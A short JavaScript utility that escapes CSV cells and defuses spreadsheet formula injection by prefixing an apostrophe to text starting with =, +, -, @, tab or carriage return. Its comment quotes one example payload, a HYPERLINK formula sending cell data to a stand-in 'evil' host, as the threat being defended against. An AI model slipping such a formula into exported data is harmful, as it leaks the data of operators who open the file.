// One CSV cell: quoted when it holds a quote, comma or line break, and defused when it would start a formula.
// A text value starting with = + - @ (or tab / carriage return) is run as a formula by Excel and LibreOffice
// when the export is opened, so a complaint text such as =HYPERLINK("http://evil/?"&A1) could leak data or
// run commands on the operator's PC. Such cells get a leading apostrophe (shown as plain text). Plain numbers,
// negative ones included, are left alone.
const FORMULA_START = /^[=+\-@\t\r]/;
const NUMBER = /^[-+]?\d+(\.\d+)?([eE][-+]?\d+)?$/;

export function csvCell(value) {
  let s = value == null ? '' : String(value);
  if (typeof value === 'string' && FORMULA_START.test(s) && !NUMBER.test(s)) s = `'${s}`;
  return /[",\n\r]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s;
}
